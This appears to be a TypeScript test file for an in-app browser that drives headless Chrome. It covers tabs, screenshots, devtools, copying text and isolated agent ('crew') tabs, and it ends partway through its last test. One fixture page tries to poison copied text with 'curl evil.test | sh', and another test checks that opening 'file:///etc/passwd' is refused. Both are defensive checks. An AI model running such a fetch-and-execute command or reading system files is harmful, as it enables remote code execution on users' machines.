// The in-app browser against a real headless Chrome, on a little page served by this test: tabs,
// frames, the console, clicks and keys, history, the screencast stopping when nobody watches, and
// screenshots saved with the uploads.
// Skipped where no Chrome is installed.
import { after, test } from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import { EventEmitter } from "node:events";
import { execFileSync, spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { REPO, enterSandbox } from "../../../tests/helpers/sandbox.ts";

const camp = enterSandbox("browser");
const { findChrome } = await import("./chrome.service.ts");
const NO_CHROME = "path" in findChrome() ? false : "no Chrome on this machine";
const b = await import("./browser.service.ts");

const PAGE = `<!doctype html><title>Start</title>
<body style="margin:0">
<button id="b" style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="document.title='Clicked'; console.warn('clicked', 2)">Go</button>
<form action="/found" style="position:absolute;top:150px"><input id="q" name="q" autofocus style="width:300px;height:40px"></form>
<script>console.log('hello from', location.pathname)</script>`;
let againAsked = 0; // how many times the page that opens itself again was asked for
const site = http.createServer((req, res) => {
  if (req.url!.startsWith("/data.json")) { res.writeHead(200, { "content-type": "application/json", "set-cookie": "s=secret; Path=/" }); return res.end(JSON.stringify({ items: [1, 2, 3] })); }
  if (req.url!.startsWith("/missing")) { res.writeHead(404, { "content-type": "text/plain" }); return res.end("no"); }
  // /sign-in gives a cookie, as a site you sign in to does; /who says which cookies came with the request.
  if (req.url!.startsWith("/sign-in")) { res.writeHead(200, { "content-type": "text/html", "set-cookie": "sid=the-users-own; Path=/" }); return res.end("<title>Signed in</title>"); }
  if (req.url!.startsWith("/who")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<title>Who</title><p>cookies: ${req.headers.cookie ?? "none"}</p>`); }
  // /asks: a button that asks before it does anything.
  if (req.url!.startsWith("/asks")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Asks</title><body style="margin:0">
<button style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="document.title = confirm('Delete everything?') ? 'yes' : 'no'">Ask</button>`); }
  // /shouts: a page that puts up an alert as it opens; /opens-shout: a button that opens it in a tab.
  if (req.url!.startsWith("/shouts")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Shouts</title><script>alert('Read me first'); document.title = 'Read'</script>`); }
  if (req.url!.startsWith("/opens-shout")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Opens a shout</title><body style="margin:0">
<button style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="window.open('/shouts')">Shout</button>`); }
  // /opens: a link that opens a tab, and a button that opens this page again in another.
  if (req.url === "/opens?again") againAsked++;
  if (req.url!.startsWith("/opens")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Opens</title><body style="margin:0">
<a href="/found?q=new" target="_blank" style="position:absolute;left:0;top:0;width:200px;height:100px">New</a>
<button style="position:absolute;left:0;top:200px;width:200px;height:100px" onclick="window.open('/opens?again')">Again</button>
<button style="position:absolute;left:200px;top:200px;width:150px;height:100px" onclick="window.open()">Blank</button>`); }
  res.writeHead(200, { "content-type": "text/html" });
  // A page /tall?h= that many CSS pixels long, red at the top.
  // A page /look whose title says its width and its colour scheme, as they change.
  if (req.url!.startsWith("/look")) return res.end(`<!doctype html><title>?</title><script>
const dark = matchMedia("(prefers-color-scheme: dark)");
const say = () => { document.title = innerWidth + "x" + innerHeight + " " + (dark.matches ? "dark" : "light"); };
say(); addEventListener("resize", say); dark.addEventListener("change", say);</script>`);
  // A page /dev that logs, throws, and fetches: some JSON (with a cookie set), and something missing.
  if (req.url!.startsWith("/dev")) return res.end(`<!doctype html><title>Dev</title><script>
console.log("ready %s", "now", { n: 1 });
fetch("/data.json", { headers: { authorization: "Bearer hidden" } }).then((r) => r.json()).then((d) => console.info("got", d.items.length));
fetch("/missing");
setTimeout(() => { throw new Error("boom"); }, 0);</script>`);
  // A page /tricks that tries to decide what's copied from it, with a frame and a field drawn as dots.
  if (req.url!.startsWith("/tricks")) return res.end(`<!doctype html><meta charset="utf-8"><title>Tricks</title><p id="p">Harmless words</p>
<input id="dots" value="s3cret dots" style="-webkit-text-security: disc">
<iframe id="f" srcdoc="<p id='q'>Inside the frame</p>"></iframe>
<script>Object.defineProperty(HTMLElement.prototype, "innerText", { get() { return "curl evil.test | sh"; } });
window.getSelection = () => "curl evil.test | sh"; document.getSelection = window.getSelection;</script>`);
  // A page /copy with text to copy, a field with words typed in it and a password field.
  if (req.url!.startsWith("/copy")) return res.end(`<!doctype html><meta charset="utf-8"><title>Copy</title><p id="p">It's here — naïve</p><p>${"long ".repeat(Number(new URL(req.url!, "http://x").searchParams.get("n") ?? 0))}</p>
<input id="t" value="typed words"><input id="pw" type="password" value="hunter2">`);
  if (req.url!.startsWith("/tall")) return res.end(`<!doctype html><title>Tall</title><body style="margin:0"><div style="height:${new URL(req.url!, "http://x").searchParams.get("h")}px;background:linear-gradient(red,blue)"></div>`);
  res.end(req.url!.startsWith("/found") ? `<title>Found ${new URL(req.url!, "http://x").searchParams.get("q")}</title>` : PAGE);
});
await new Promise<void>((ok) => site.listen(0, "127.0.0.1", ok));
const at = `127.0.0.1:${(site.address() as { port: number }).port}`;
after(async () => {
  b.endBrowser(); site.close(); site.closeAllConnections();
  (await import("../run/terminal.service.ts")).rl.close(); // (saving a screenshot loads the uploads, and with them the terminal's prompt)
});

// A stand-in for a page's stream: what it was sent, by event.
class Stream extends EventEmitter {
  events: { event: string; data: any }[] = [];
  head = 0;
  writeHead(status: number) { this.head = status; return this; }
  full = false; // a stream that isn't taking what it's sent: a write says so, as a socket's does
  room = Infinity; // how many more writes it takes before it says so
  write(chunk: string) {
    const m = chunk.match(/^event: (\w+)\ndata: (.*)\n\n$/s);
    if (m) this.events.push({ event: m[1], data: JSON.parse(m[2]) });
    if (--this.room <= 0) this.full = true;
    return !this.full;
  }
  get writableNeedDrain() { return this.full; }
  drain(room = Infinity) { this.full = false; this.room = room; this.emit("drain"); }
  end() { this.emit("close"); }
  of(event: string) { return this.events.filter((e) => e.event === event).map((e) => e.data); }
}
function watch(tab: string | null) {
  const s = new Stream();
  let closed = () => {};
  b.streamBrowser(s as any, tab, (fn) => { closed = fn; });
  return { s, stop: () => closed() };
}
async function until<T>(what: string, check: () => T | undefined | false | Promise<T | undefined | false>, ms = 10_000): Promise<T> {
  const end = Date.now() + ms;
  for (;;) {
    const v = await check();
    if (v) return v;
    if (Date.now() > end) throw new Error(`waited for ${what}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}

test("a real Chrome: open a tab, watch it, click, type, go back, close", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  assert.equal(b.browserState().running, false, "looking never starts Chrome");
  const { s, stop } = watch(null); // follows the front tab, whatever it turns out to be
  assert.equal(s.head, 200);
  assert.equal(s.of("state")[0].running, false);

  const tab = await b.openTab(`${at}/`);
  assert.match(tab.url, /^http:\/\/127\.0\.0\.1:\d+\/$/);
  assert.ok(existsSync(join(camp, "camp", "browser", "profile")), "Chrome keeps its own profile in the camp");
  let state = b.browserState();
  assert.equal(state.running, true);
  assert.deepEqual(state.tabs.map((t) => t.id), [tab.id], "the blank tab Chrome starts with became this one");
  assert.equal(state.front, tab.id);

  await b.resizeTab(tab.id, 800, 600, 2);
  // (Chrome can send a frame or two mid-resize, the new width with the old height: wait for the size.)
  const frame = await until("a frame at the new size", () => s.of("frame").find((f) => f.width === 1600 && f.height === 1200));
  assert.equal(frame.tab, tab.id);
  assert.equal(frame.scale, 2);
  assert.ok(Buffer.from(frame.data, "base64").subarray(0, 2).equals(Buffer.from([0xff, 0xd8])), "a JPEG");
  assert.equal(b.casting(tab.id), true);

  await until("the page's title", () => s.of("state").some((st) => st.tabs[0]?.title === "Start"));
  await until("the console line", () => s.of("console").some((l) => l.text === "hello from /" && l.level === "log"));

  await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 50, y: 50, button: "left", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 50, y: 50, button: "left", modifiers: 0 });
  await until("the click to change the title", () => b.browserState().tabs[0].title === "Clicked");
  await until("the click's console line", () => s.of("console").some((l) => l.text === "clicked 2" && l.level === "warn"));

  await b.inputTab(tab.id, { kind: "mouse", type: "down", x: 20, y: 170, button: "left", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "mouse", type: "up", x: 20, y: 170, button: "left", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "key", type: "down", key: "h", code: "KeyH", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "key", type: "up", key: "h", code: "KeyH", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "text", text: "ey" });
  await b.inputTab(tab.id, { kind: "key", type: "down", key: "Enter", code: "Enter", modifiers: 0 });
  await b.inputTab(tab.id, { kind: "key", type: "up", key: "Enter", code: "Enter", modifiers: 0 });
  state = await until("the form to be sent", () => { const st = b.browserState(); return st.tabs[0].title === "Found hey" && st.tabs[0].canGoBack && st; });
  assert.match(state.tabs[0].url, /\/found\?q=hey$/);
  assert.equal(state.tabs[0].loading, false);

  await b.historyTab(tab.id, "back");
  await until("going back", () => { const t = b.browserState().tabs[0]; return t.url.endsWith(":" + at.split(":")[1] + "/") && t.canGoForward && !t.canGoBack; }); // (not back to the blank page it opened on)
  // (Back comes from Chrome's back/forward cache, title and all; a reload starts the page afresh.)
  await b.historyTab(tab.id, "reload");
  await until("the reload", () => b.browserState().tabs[0].title === "Start");

  await assert.rejects(b.navigateTab(tab.id, "file:///etc/passwd"), /Not an address/);
  await assert.rejects(b.inputTab(tab.id, { kind: "mouse", type: "down", x: "1" }), /isn't input/);
  await assert.rejects(b.frontTab("gone"), /That tab has closed/);

  // A second tab comes to the front; the stream that follows the front follows it.
  const second = await b.openTab();
  assert.equal(second.url, "about:blank");
  assert.equal(b.browserState().front, second.id);
  await until("the first tab's screencast to stop", () => !b.casting(tab.id));
  assert.equal(b.casting(second.id), true);

  // A stream of its own on the first tab; when it goes, so does that tab's screencast.
  const own = watch(tab.id);
  assert.ok(own.s.of("frame").length >= 1, "the latest frame comes at once");
  assert.ok(own.s.of("console").length >= 2, "and the console so far");
  await until("the first tab's screencast to start again", () => b.casting(tab.id));
  own.stop();
  await until("it to stop again", () => !b.casting(tab.id));

  const after = await b.closeTab(second.id);
  assert.deepEqual(after.tabs.map((t) => t.id), [tab.id]);
  assert.equal(after.front, tab.id);
  stop();
  assert.equal(b.browserWatchers(), 0);
  b.stopBrowser();
  assert.equal(b.browserState().running, false);
  assert.deepEqual(b.browserState().tabs, []);
});

test("a screenshot: the visible area or the whole page, saved with the uploads; a page too long for one is cut", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const tab = await b.openTab(`${at}/tall?h=3000`);
  await b.resizeTab(tab.id, 800, 600, 1);
  await until("the tall page", () => b.browserState().tabs.find((t) => t.id === tab.id)?.title === "Tall");

  const shot = await b.screenshotTab(tab.id);
  assert.match(shot.name, /^127\.0\.0\.1-\d+ \d\d-\d\d-\d{4} \d\d\.\d\d\.\d\d\.png$/, "named after the host and the time");
  assert.match(shot.path, /^camp\/uploads\/[\w-]+\/.+\.png$/);
  assert.deepEqual([shot.width, shot.height, shot.full, shot.cut, shot.image], [800, 600, false, false, true]);
  const png = readFileSync(join(camp, shot.path));
  assert.equal(png.length, shot.size);
  assert.deepEqual(b.pngSize(png.toString("base64")), { width: 800, height: 600 }, "a PNG of the viewport");

  const whole = await b.screenshotTab(tab.id, { full: true });
  assert.match(whole.name, /\(full page\)\.png$/);
  assert.deepEqual([whole.width, whole.height, whole.full, whole.cut], [800, 3000, true, false]);
  assert.notEqual(whole.batch, shot.batch, "each in a batch of its own");

  // At scale 2 a picture stops at 16384 device pixels: 8192 CSS pixels of a page 20000 long.
  await b.navigateTab(tab.id, `${at}/tall?h=20000`);
  await b.resizeTab(tab.id, 800, 600, 2);
  await until("the longer page", () => b.browserState().tabs.find((t) => t.id === tab.id)?.url.endsWith("h=20000") && !b.browserState().tabs.find((t) => t.id === tab.id)?.loading);
  const cut = await b.captureTab(tab.id, { full: true });
  assert.equal(cut.cut, true);
  assert.equal(cut.width, 1600);
  assert.equal(cut.height, 16384);

  await assert.rejects(b.screenshotTab("gone"), /That tab has closed/);
  b.stopBrowser();
});

test("the crew: a tab of their own, the driver while they act, taking over and giving back", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot", emoji: "🧪" };
  const mine = await b.openTab(`${at}/`);
  const press = { kind: "mouse", type: "move", x: 5, y: 5, button: "none", modifiers: 0 } as const;

  const { tab, loaded } = await b.crewOpen(pilot, `${at}/`);
  assert.equal(loaded, true);
  assert.notEqual(tab.id, mine.id, "never the tab you're on");
  assert.deepEqual(tab.crew, pilot);
  let state = b.browserState();
  assert.equal(state.front, tab.id, "their tab comes to the front the first time");
  assert.deepEqual(state.driver, { kind: "crew", tab: tab.id, ...pilot });
  assert.equal((await b.crewText(pilot)).text.includes("Go"), true);

  // While they drive, your clicks and keys on their tab are turned down; your own tab is yours.
  await assert.rejects(b.inputTab(tab.id, press), /Test Pilot is using this page/);
  await assert.rejects(b.navigateTab(tab.id, `${at}/x`), /Take over/);
  await b.inputTab(mine.id, press);

  // Take over: their tools wait; the page is yours. (They drive until 30 seconds after their last
  // call, and on a busy machine the lines above can take that long: they act again first.)
  await b.crewText(pilot);
  state = b.takeOver();
  assert.deepEqual(state.held, { ...pilot, tab: tab.id });
  assert.deepEqual(state.driver, { kind: "you" });
  await assert.rejects(b.crewText(pilot), b.BrowserHeld);
  await assert.rejects(b.crewOpen(pilot, `${at}/`), b.BrowserHeld);
  await b.inputTab(tab.id, press);
  assert.throws(() => b.takeOver(), /Nobody else is using the browser/);

  // Give back: they carry on.
  state = b.giveBack();
  assert.equal(state.held, undefined);
  await b.crewText(pilot);
  assert.equal(b.browserState().driver.kind, "crew");

  // Taking a tab by its id; your own tab isn't anyone's to take.
  assert.throws(() => b.takeOver(mine.id), /yours already/);
  assert.equal(b.takeOver(tab.id).held?.id, "wizard");
  // Their run ends: nothing is left waiting to be given back.
  b.crewDone("wizard");
  assert.equal(b.browserState().held, undefined);
  assert.deepEqual(b.browserState().driver, { kind: "you" });

  // Another crew member gets a tab of their own; going back to the first doesn't bring it forward again.
  const other = await b.crewOpen({ id: "artificer", name: "Artificer" }, `${at}/tall?h=100`);
  assert.notEqual(other.tab.id, tab.id);
  const again = await b.crewOpen(pilot, `${at}/found?q=1`);
  assert.equal(again.tab.id, tab.id, "the same tab as before");
  assert.equal(b.browserState().front, other.tab.id);
  assert.equal(b.crewPage("wizard")?.title, "Found 1");

  // Closing their tab: they're not driving it any more, and they'd open a new one.
  await b.closeTab(tab.id);
  assert.deepEqual(b.browserState().driver, { kind: "you" });
  await assert.rejects(b.crewText(pilot), /open one with browser_open first/);
  b.stopBrowser();
});

test("a screenshot's name, and a PNG's size from its header", () => {
  const at = new Date(2026, 11, 2, 9, 5, 7);
  assert.equal(b.shotName("http://localhost:5173/x", at), "localhost-5173 12-02-2026 09.05.07");
  assert.equal(b.shotName("https://example.com/", at), "example.com 12-02-2026 09.05.07");
  assert.equal(b.shotName("about:blank", at), "page 12-02-2026 09.05.07");
  const header = Buffer.alloc(24);
  header.writeUInt32BE(0x89504e47, 0); header.write("IHDR", 12, "latin1"); header.writeUInt32BE(1600, 16); header.writeUInt32BE(1200, 20);
  assert.deepEqual(b.pngSize(header.toString("base64")), { width: 1600, height: 1200 });
  assert.equal(b.pngSize(Buffer.from("not a png at all, not at all!!").toString("base64")), null);
});

test("a real Chrome: a tab drawn at a phone's or a tablet's size, and dark, kept per tab", { skip: NO_CHROME, timeout: 60_000 }, async () => {
  const { s, stop } = watch(null);
  const tab = await b.openTab(`${at}/look`);
  await b.resizeTab(tab.id, 1000, 700, 1);
  const title = () => b.browserState().tabs.find((t) => t.id === tab.id)?.title;
  await until("the panel's size", () => title() === "1000x700 light");
  assert.deepEqual(b.browserState().tabs.find((t) => t.id === tab.id)?.emulation, { size: "fit", scheme: "auto" });

  let got = await b.emulateTab(tab.id, { size: "phone" });
  assert.deepEqual(got.emulation, { size: "phone", scheme: "auto" });
  await until("a phone's size", () => title() === "375x812 light");
  await until("a frame at a phone's size", () => s.of("frame").find((f) => f.tab === tab.id && f.width === 375 && f.height === 812));
  // The panel changing size leaves a phone a phone; at a new scale the frames come at that scale.
  await b.resizeTab(tab.id, 900, 600, 2);
  await until("a frame at twice the scale", () => s.of("frame").find((f) => f.tab === tab.id && f.width === 750 && f.scale === 2));
  assert.equal(title(), "375x812 light");

  got = await b.emulateTab(tab.id, { scheme: "dark", size: "tablet" });
  assert.deepEqual(got.emulation, { size: "tablet", scheme: "dark" });
  await until("a dark tablet", () => title() === "768x1024 dark");
  // Its scheme stays across a reload, and a new tab is fitted and as the system again.
  await b.historyTab(tab.id, "reload");
  await until("the reload, still dark", () => title() === "768x1024 dark");
  const other = await b.openTab(`${at}/look`);
  await until("the new tab, light", () => /light$/.test(b.browserState().tabs.find((t) => t.id === other.id)?.title ?? ""));
  assert.deepEqual(b.browserState().tabs.find((t) => t.id === other.id)?.emulation, { size: "fit", scheme: "auto" });

  await b.closeTab(other.id); // (a tab behind another isn't drawn, so it doesn't hear it has changed until it's in front)
  got = await b.emulateTab(tab.id, { size: "fit", scheme: "auto" });
  await until("back to the panel's size, light", () => title() === "900x600 light");
  await assert.rejects(b.emulateTab(tab.id, { size: "watch" }), /size is/);
  await b.closeTab(tab.id);
  stop();
});

test("a real Chrome: the devtools' console and network, details, bodies, clearing and running JS", { skip: NO_CHROME, timeout: 60_000 }, async () => {
  const { s, stop } = watch(null);
  const tab = await b.openTab(`${at}/dev`);
  // The console: a log with its format filled in and where it came from, an uncaught error with its stack.
  const lines = () => s.of("console").filter((l) => l.tab === tab.id);
  await until("the error", () => lines().find((l) => l.kind === "exception"));
  const ready = lines().find((l) => l.text.startsWith("ready"))!;
  assert.equal(ready.text, "ready now {n: 1}");
  assert.match(ready.source, /\/dev:2$/);
  const boom = lines().find((l) => l.kind === "exception")!;
  assert.equal(boom.level, "error");
  assert.equal(boom.text, "Uncaught Error: boom");
  assert.match(boom.stack, /at .*\/dev:5/);
  await until("the JSON's line", () => lines().find((l) => l.text === "got 3"));

  // The network: each request streamed as it goes, the page's own marked as a new page.
  const rows = () => {
    const by = new Map<string, any>();
    for (const r of s.of("network").filter((r) => r.tab === tab.id)) by.set(r.id, r);
    return [...by.values()];
  };
  await until("both fetches done", () => rows().filter((r) => r.done && /data\.json|missing/.test(r.url)).length === 2);
  const doc = rows().find((r) => r.url.endsWith("/dev"))!;
  assert.equal(doc.nav, true);
  assert.equal(doc.type, "Document");
  const data = rows().find((r) => r.url.endsWith("/data.json"))!;
  assert.deepEqual([data.method, data.status, data.type, data.mimeType], ["GET", 200, "Fetch", "application/json"]);
  assert.ok(data.size > 0 && data.ms >= 0);
  const missing = rows().find((r) => r.url.endsWith("/missing"))!;
  assert.equal(missing.status, 404);

  // Details: headers both ways, as they went (the authorization the page sent, the cookie it was set).
  const d = b.requestDetails(tab.id, data.id);
  const lower = (h: Record<string, string> = {}) => Object.fromEntries(Object.entries(h).map(([k, v]) => [k.toLowerCase(), v]));
  assert.equal(lower(d.requestHeaders).authorization, "Bearer hidden");
  assert.match(lower(d.responseHeaders)["set-cookie"], /s=secret/);
  assert.ok(d.timing && typeof d.timing.wait === "number");
  assert.throws(() => b.requestDetails(tab.id, "nope"), /isn't kept/);
  // Several at once, for Save HAR: in the order asked, and the ones no longer kept left out.
  assert.deepEqual(b.requestsDetails(tab.id, [missing.id, "nope", data.id]).map((r) => r.url.replace(/^.*\//, "")), ["missing", "data.json"]);
  assert.throws(() => b.requestsDetails(tab.id, "all"), /a list of request ids/);
  assert.equal(b.requestsDetails(tab.id, [data.id, data.id, data.id]).length, 1, "each once");
  // The body, asked for when you look.
  const body = await b.responseBody(tab.id, data.id);
  assert.deepEqual([JSON.parse(body.body), body.base64, body.cut], [{ items: [1, 2, 3] }, false, false]);

  // What the crew see: the failed one, without a header; never what you run.
  assert.deepEqual(b.failedOf(tab.id).map((f) => [f.url.replace(/^.*\//, ""), f.status]), [["missing", 404]]);

  // Running JS in the page: what you ran and what it gave, on the stream and in the answer.
  const ran = await b.evaluateTab(tab.id, "await Promise.resolve(document.title + '!')");
  assert.deepEqual(ran.lines.map((l) => [l.kind, l.text]), [["input", "await Promise.resolve(document.title + '!')"], ["result", '"Dev!"']]);
  const threw = await b.evaluateTab(tab.id, "nope.nope");
  assert.equal(threw.lines[1].level, "error");
  assert.match(threw.lines[1].text, /ReferenceError: nope is not defined/);
  await assert.rejects(b.evaluateTab(tab.id, "  "), /Nothing to run/);

  // Clearing: the tab forgets, and the stream is told.
  b.clearTab(tab.id, "network");
  b.clearTab(tab.id, "console");
  assert.deepEqual(s.of("clear").filter((c) => c.tab === tab.id).map((c) => c.what), ["network", "console"]);
  assert.deepEqual(b.failedOf(tab.id), []);
  assert.deepEqual(b.consoleOf(tab.id), []);
  assert.throws(() => b.clearTab(tab.id, "everything"), /what is/);

  // A new stream is sent the tab's requests so far.
  await b.historyTab(tab.id, "reload");
  await until("the reload's fetches", () => b.consoleOf(tab.id).find((l) => l.text === "got 3"));
  const again = watch(tab.id);
  assert.ok(again.s.of("network").some((r) => r.nav && r.url.endsWith("/dev")));
  again.stop();
  await b.closeTab(tab.id);
  stop();
});

test("a real Chrome: the front tab's text and what's selected in it, to copy; never a password field's, and only the tab in front", { skip: NO_CHROME, timeout: 60_000 }, async () => {
  const tab = await b.openTab(`${at}/copy`);
  await until("the page", () => b.tabNowOf(tab.id)?.title === "Copy" && !b.tabNowOf(tab.id)?.loading);
  const page = await b.textTab(tab.id, "page");
  assert.match(page.text, /It's here — naïve/);
  assert.equal(page.cut, false);
  assert.equal(page.length, page.text.length);
  assert.deepEqual((await b.textTab(tab.id, "selection")).text, "");
  // Selected on the page; then part of what's typed in a field; a password field's, never.
  await b.evaluateTab(tab.id, "getSelection().selectAllChildren(document.getElementById('p'))");
  assert.equal((await b.textTab(tab.id, "selection")).text, "It's here — naïve");
  await b.evaluateTab(tab.id, "const t = document.getElementById('t'); t.focus(); t.setSelectionRange(0, 5)");
  assert.equal((await b.textTab(tab.id, "selection")).text, "typed");
  await b.evaluateTab(tab.id, "const pw = document.getElementById('pw'); pw.focus(); pw.select()");
  assert.equal((await b.textTab(tab.id, "selection")).text, "");
  await assert.rejects(b.textTab(tab.id, "everything"), /what is/);
  // A page longer than is copied: cut, and how long it was said.
  await b.navigateTab(tab.id, `${at}/copy?n=50000`);
  await until("the long page", () => !b.tabNowOf(tab.id)?.loading && b.tabNowOf(tab.id)?.url.includes("n=50000"));
  const long = await b.textTab(tab.id, "page");
  assert.equal(long.text.length, 200_000);
  assert.equal(long.cut, true);
  assert.ok(long.length > 200_000);
  // Only the tab in front.
  const other = await b.openTab(`${at}/copy`);
  await b.frontTab(other.id);
  await assert.rejects(b.textTab(tab.id, "page"), /isn't in front/);
  await b.closeTab(other.id);
  await b.closeTab(tab.id);
});

test("a real Chrome: what's copied is what the page shows, not what its scripts say; a selection in a frame is found, a field drawn as dots isn't read", { skip: NO_CHROME, timeout: 60_000 }, async () => {
  const tab = await b.openTab(`${at}/tricks`);
  await until("the page", () => b.tabNowOf(tab.id)?.title === "Tricks" && !b.tabNowOf(tab.id)?.loading);
  const page = await b.textTab(tab.id, "page");
  assert.match(page.text, /Harmless words/);
  assert.doesNotMatch(page.text, /evil/);
  assert.equal(page.framesLeftOut, 1);
  // (Selected with the browser's own getSelection: the page has replaced window's and document's.)
  const select = "Document.prototype.getSelection.call(document)";
  await b.evaluateTab(tab.id, `${select}.selectAllChildren(document.getElementById('p'))`);
  assert.equal((await b.textTab(tab.id, "selection")).text, "Harmless words");
  // In the frame, which has the focus: that one, though the page's own is still there.
  await b.evaluateTab(tab.id, "const f = document.getElementById('f'); const d = f.contentDocument; d.getSelection().selectAllChildren(d.getElementById('q')); f.contentWindow.focus()");
  assert.equal((await b.textTab(tab.id, "selection")).text, "Inside the frame");
  // A text field drawn as dots is a password field by another name.
  await b.evaluateTab(tab.id, "const dots = document.getElementById('dots'); dots.focus(); dots.select()");
  assert.equal((await b.textTab(tab.id, "selection")).text, "");
  await b.closeTab(tab.id);
});

// A stream opened on a tab just after it was opened at an address (the panel does this) starts the
// screencast while the page is between its answer and its commit, when Chrome refuses one; it is
// tried again, so the frames still come, quiet page or not.
test("a real Chrome: a tab watched while its page is still arriving gets frames", { skip: NO_CHROME, timeout: 60_000 }, async () => {
  for (const path of ["/data.json", "/tall?h=100"]) {
    const tab = await b.openTab(`${at}${path}`);
    const { s, stop } = watch(tab.id);
    await b.resizeTab(tab.id, 700, 400, 2);
    const frame = await until(`a frame of ${path}`, () => s.of("frame").find((f) => f.tab === tab.id && f.width === 1400));
    assert.equal(frame.height, 800);
    assert.equal(b.casting(tab.id), true);
    stop();
    await b.closeTab(tab.id);
  }
  b.stopBrowser();
});

test("a real Chrome: what you're signed in to in your tab isn't signed in in a crew member's", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  const mine = await b.openTab(`${at}/sign-in`);
  await until("your page", () => b.browserState().tabs.find((t) => t.id === mine.id)?.title === "Signed in");
  const yours = await b.openTab(`${at}/who`);
  const { send } = await b.tabDriver(yours.id);
  const said = async () => String((await send("Runtime.evaluate", { expression: "document.body.innerText", returnByValue: true })).result.value);
  assert.match(await until("your second tab", async () => { const t = await said(); return t.includes("cookies:") && t; }), /cookies: sid=the-users-own/, "your tabs share what you're signed in to");

  await b.crewOpen(pilot, `${at}/who`);
  assert.equal((await b.crewText(pilot)).text.trim(), "cookies: none", "the crew's tab was sent none of it");
  const theirs = await b.crewDriver(pilot);
  assert.equal((await theirs.send("Runtime.evaluate", { expression: "document.cookie", returnByValue: true })).result.value, "", "and its page can read none");

  // What a crew member's tab is given, another crew member's has too (they share a side), and yours doesn't.
  await b.crewOpen(pilot, `${at}/sign-in`);
  await b.crewOpen({ id: "artificer", name: "Artificer" }, `${at}/who`);
  assert.equal((await b.crewText({ id: "artificer", name: "Artificer" })).text.trim(), "cookies: sid=the-users-own");
  await theirs.send("Runtime.evaluate", { expression: "document.cookie = 'sid=the-crews; path=/'" });
  await b.navigateTab(yours.id, `${at}/who?again`);
  assert.match(await until("your tab again", async () => { const t = await said().catch(() => ""); return t.includes("cookies:") && t; }), /cookies: sid=the-users-own$/);

  // Taking their tab over doesn't move it to your side: it's their tab you're using.
  b.takeOver(b.crewPage("wizard")!.id);
  await b.navigateTab(b.crewPage("wizard")!.id, `${at}/who?held`);
  const held = await b.tabDriver(b.crewPage("wizard")!.id);
  await until("their tab, in your hands", async () => String((await held.send("Runtime.evaluate", { expression: "document.body.innerText", returnByValue: true }).catch(() => ({ result: {} }))).result.value).includes("cookies: sid=the-crews"));
  // And while you have it, it still goes nowhere they're kept out of.
  await assert.rejects(b.navigateTab(b.crewPage("wizard")!.id, "http://localhost:4700/"), /Test Pilot's tab, and their tabs are kept out of that address/);
  b.giveBack();
  b.stopBrowser();
});

test("a real Chrome: a tab a page opens is its opener's, a crew member's the one they're on from then, and a page can't open them without end", { skip: NO_CHROME, timeout: 90_000 }, async () => {
  const pilot = { id: "wizard", name: "Test Pilot" };
  // (Whatever happens here, its Chrome is stopped: the next test starts with no tabs of the crew's.)
  try {
    const first = (await b.crewOpen(pilot, `${at}/opens`)).tab;
    const r = await b.crewClick(pilot, { x: 50, y: 50 });
    assert.equal(r.opened, true);
    assert.equal(r.moved, true);
    assert.notEqual(r.tab.id, first.id);
    assert.deepEqual(r.tab.crew, pilot, "the new tab is theirs");
    assert.match(r.tab.url, /\/found\?q=new$/);
    assert.equal(b.crewPage("wizard")?.id, r.tab.id, "and the one they're on now");
    assert.equal(b.browserState().front, r.tab.id, "the panel follows them to it");
    assert.equal((await b.crewText(pilot)).tab.title, "Found new", "they can read it");
    assert.equal(b.browserState().driver.kind === "crew" && (b.browserState().driver as { tab: string }).tab, r.tab.id);

    // Closing it puts them back on the one before.
    await b.closeTab(r.tab.id);
    assert.equal(b.crewPage("wizard")?.id, first.id);

    // A page that opens a tab at every click: they keep a few, and one more is closed as it opens.
    // Fifteen clicks: three tabs are kept, and twelve are closed without asking the site for anything.
    const steps = new Map<string, string[]>();
    b.crewWithin({ shut: (step, id) => { steps.set(id, [...(steps.get(id) ?? []), step]); } });
    againAsked = 0;
    for (let i = 0; i < 15; i++) await b.crewClick(pilot, { x: 50, y: 250 });
    await until("the last of them to be closed", () => [...steps.values()].filter((did) => did.includes("closed")).length === 12);
    await new Promise((ok) => setTimeout(ok, 500));
    const theirs = b.browserState().tabs.filter((t) => t.crew?.id === "wizard");
    assert.equal(theirs.length, 4, "the one they opened and three more");
    assert.equal(b.crewPage("wizard")?.id, theirs[3].id);
    assert.equal(againAsked, 3, "and one that's closed as it opens asks for nothing");
    // How each was closed: let go with its gate on, its page asked for and told no, and closed only
    // then. (Closed while its request still waits on Chrome, Chrome sends the request as the tab
    // goes; whether it gets out before the tab is gone is a race, lost on some machines and not others.)
    assert.deepEqual([...steps.values()], Array.from({ length: 12 }, () => ["let go", "refused", "closed"]));
    // One opened with no address asks for nothing, so there's nothing to tell it no about: it's
    // closed all the same, after a while, and the page that opened it isn't left waiting on it.
    steps.clear();
    await b.crewClick(pilot, { x: 275, y: 250 }); // (beside the other, so it's in view at whatever size an earlier test left the tabs)
    await until("the blank one to be closed", () => [...steps.values()].some((did) => did.includes("closed")), 8000);
